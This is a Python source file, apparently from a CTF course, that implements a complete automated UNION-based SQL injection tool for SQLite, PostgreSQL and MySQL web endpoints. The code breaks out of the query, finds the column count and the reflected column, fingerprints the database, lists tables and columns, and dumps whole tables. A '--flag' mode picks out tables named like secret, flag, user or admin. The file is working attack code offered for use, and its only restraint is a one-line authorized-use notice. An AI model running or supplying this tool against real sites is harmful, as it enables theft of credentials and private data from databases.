"""[EXTRA] General UNION-based SQL injection solver (SQLite / PostgreSQL / MySQL).

WHEN:
- A GET endpoint reflects rows from a query you can break out of with `'`.
- You want to enumerate tables/columns and dump a value (e.g. a flag) quickly.

AUTHORIZED USE ONLY. Run this against the course CTF servers or your own local
copy, never against systems you have no explicit permission to test.

How it works:
- You give a URL with the literal marker `INJECT` where your input lands, e.g.
      http://host:50010/search?q=INJECT
- The tool breaks out with a quote, finds the column count, finds which column
  is shown as text, fingerprints the engine, and then reads metadata by wrapping
  each value between unique markers so it can be parsed out of ANY response body
  (JSON, HTML, plain text).

Examples:
    python3 sqli_solver.py --url "http://host:50010/search?q=INJECT" --tables
    python3 sqli_solver.py --url "http://host:50010/search?q=INJECT" --columns secrets
    python3 sqli_solver.py --url "http://host:50010/search?q=INJECT" --dump secrets
    python3 sqli_solver.py --url "http://host:50010/search?q=INJECT" --flag
"""
import argparse
import re
import sys
from urllib.parse import quote
from urllib.request import Request, urlopen
from urllib.error import HTTPError, URLError

MARK_A, MARK_B = "zZq1", "1qZz"          # unique delimiters around each value
ROWSEP = "~|~"                            # between rows
COLSEP = "~:~"                            # between columns of one row
EXTRACT_RE = re.compile(re.escape(MARK_A) + "(.*?)" + re.escape(MARK_B), re.S)
ERROR_HINTS = ("sql", "syntax", "token", "no such", "unrecognized", "column",
               "union", "unterminated", "near ", "does not", "error")

# Per-engine building blocks. {t} = table name, {c} = column name.
ENGINES = {
    "sqlite": {
        "version": "sqlite_version()",
        "tables": "SELECT group_concat(name,'" + ROWSEP + "') FROM sqlite_master WHERE type='table'",
        "columns": "SELECT group_concat(name,'" + ROWSEP + "') FROM pragma_table_info('{t}')",
        "cast": "{c}",
    },
    "postgres": {
        "version": "version()",
        "tables": "SELECT string_agg(table_name,'" + ROWSEP + "') FROM information_schema.tables WHERE table_schema='public'",
        "columns": "SELECT string_agg(column_name,'" + ROWSEP + "') FROM information_schema.columns WHERE table_name='{t}'",
        "cast": "({c})::text",
    },
    "mysql": {
        "version": "version()",
        "tables": "SELECT group_concat(table_name SEPARATOR '" + ROWSEP + "') FROM information_schema.tables WHERE table_schema=database()",
        "columns": "SELECT group_concat(column_name SEPARATOR '" + ROWSEP + "') FROM information_schema.columns WHERE table_name='{t}'",
        "cast": "{c}",
    },
}


class Target:
    def __init__(self, url, quote_char="'", comment="-- -"):
        if "INJECT" not in url:
            sys.exit("URL must contain the marker INJECT where your input lands.")
        self.url, self.q, self.comment = url, quote_char, comment
        self.ncols = None
        self.textcol = None
        self.engine = None

    def send(self, payload):
        target = self.url.replace("INJECT", quote(payload, safe=""))
        try:
            with urlopen(Request(target, method="GET"), timeout=15) as r:
                return r.status, r.read().decode("utf-8", "replace")
        except HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")
        except URLError as e:
            sys.exit(f"Network error: {e}")

    def is_error(self, status, body):
        low = body.lower()
        return status >= 400 or any(h in low for h in ("error", "syntax", "no such token", "unrecognized"))

    # --- discovery -------------------------------------------------------
    def inject(self, tail):
        """Close the string, add `tail`, comment the trailing quote away."""
        return f"{self.q} {tail} {self.comment}"

    def confirm(self):
        s, b = self.send(self.q)                 # a lone quote should break the query
        if not self.is_error(s, b):
            print("[!] A lone quote did not error; endpoint may not be injectable here.")
        else:
            print(f"[+] Injectable: lone quote -> {b.strip()[:80]}")

    def column_count(self):
        for n in range(1, 21):
            nulls = ",".join(["NULL"] * n)
            s, b = self.send(self.inject(f"UNION SELECT {nulls}"))
            if not self.is_error(s, b):
                self.ncols = n
                print(f"[+] Column count: {n}")
                return n
        sys.exit("[-] Could not determine column count (<=20).")

    def find_text_column(self):
        token = MARK_A + "txt" + MARK_B
        for i in range(self.ncols):
            cols = ["NULL"] * self.ncols
            cols[i] = f"'{MARK_A}txt{MARK_B}'"
            s, b = self.send(self.inject("UNION SELECT " + ",".join(cols)))
            if token in b:
                self.textcol = i
                print(f"[+] Text-reflecting column: index {i} (0-based)")
                return i
        sys.exit("[-] No column reflected a text marker.")

    def wrapped(self, expr, engine):
        """SELECT list that puts MARK_A || expr || MARK_B into the text column."""
        cols = ["NULL"] * self.ncols
        cols[self.textcol] = f"'{MARK_A}'||({expr})||'{MARK_B}'"
        if engine == "mysql":                    # MySQL has no || concat by default
            cols[self.textcol] = f"concat('{MARK_A}',({expr}),'{MARK_B}')"
        return "UNION SELECT " + ",".join(cols)

    def extract(self, expr, engine):
        s, b = self.send(self.inject(self.wrapped(expr, engine)))
        m = EXTRACT_RE.search(b)
        return m.group(1) if m else None

    def detect_engine(self):
        for name, cfg in ENGINES.items():
            val = self.extract(cfg["version"], name)
            if val:
                self.engine = name
                print(f"[+] Engine: {name}  (version: {val[:60]})")
                return name
        sys.exit("[-] Could not fingerprint the engine via version().")

    # --- actions ---------------------------------------------------------
    def _rows(self, expr):
        val = self.extract(expr, self.engine)
        return [x for x in val.split(ROWSEP)] if val else []

    def tables(self):
        return self._rows(ENGINES[self.engine]["tables"])

    def columns(self, table):
        return self._rows(ENGINES[self.engine]["columns"].format(t=table))

    def dump(self, table, cols):
        cast = ENGINES[self.engine]["cast"]
        joined = ("||'" + COLSEP + "'||").join(cast.format(c=c) for c in cols)
        if self.engine == "mysql":
            joined = f"concat_ws('{COLSEP}'," + ",".join(cols) + ")"
            expr = f"SELECT group_concat({joined} SEPARATOR '{ROWSEP}') FROM {table}"
        elif self.engine == "postgres":
            expr = f"SELECT string_agg({joined},'{ROWSEP}') FROM {table}"
        else:
            expr = f"SELECT group_concat({joined},'{ROWSEP}') FROM {table}"
        return [r.split(COLSEP) for r in self._rows(expr)]


def setup(target):
    target.confirm()
    target.column_count()
    target.find_text_column()
    target.detect_engine()


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", required=True, help="Target URL with the literal marker INJECT.")
    ap.add_argument("--engine", choices=["auto", "sqlite", "postgres", "mysql"], default="auto")
    ap.add_argument("--quote", default="'", help="Breakout quote character (default ').")
    ap.add_argument("--comment", default="-- -", help="Comment sequence (default '-- -').")
    ap.add_argument("--tables", action="store_true", help="List tables.")
    ap.add_argument("--columns", metavar="TABLE", help="List columns of TABLE.")
    ap.add_argument("--dump", metavar="TABLE", help="Dump TABLE (all columns, or use --cols).")
    ap.add_argument("--cols", help="Comma-separated columns for --dump.")
    ap.add_argument("--flag", action="store_true", help="Auto: find a secret-ish table and dump it.")
    args = ap.parse_args()

    t = Target(args.url, args.quote, args.comment)
    setup(t)
    if args.engine != "auto":
        t.engine = args.engine

    if args.tables:
        print("\nTables:")
        for name in t.tables():
            print("  -", name)
    if args.columns:
        print(f"\nColumns of {args.columns}:")
        for name in t.columns(args.columns):
            print("  -", name)
    if args.dump or args.flag:
        table = args.dump
        if args.flag and not table:
            tables = t.tables()
            table = next((x for x in tables if re.search(r"secret|flag|user|admin", x, re.I)), None)
            if not table:
                sys.exit(f"[-] No obvious secret table among: {tables}")
            print(f"[+] Auto-selected table: {table}")
        cols = args.cols.split(",") if args.cols else t.columns(table)
        print(f"\nDump of {table} ({', '.join(cols)}):")
        for row in t.dump(table, cols):
            print("  " + " | ".join(row))


if __name__ == "__main__":
    main()
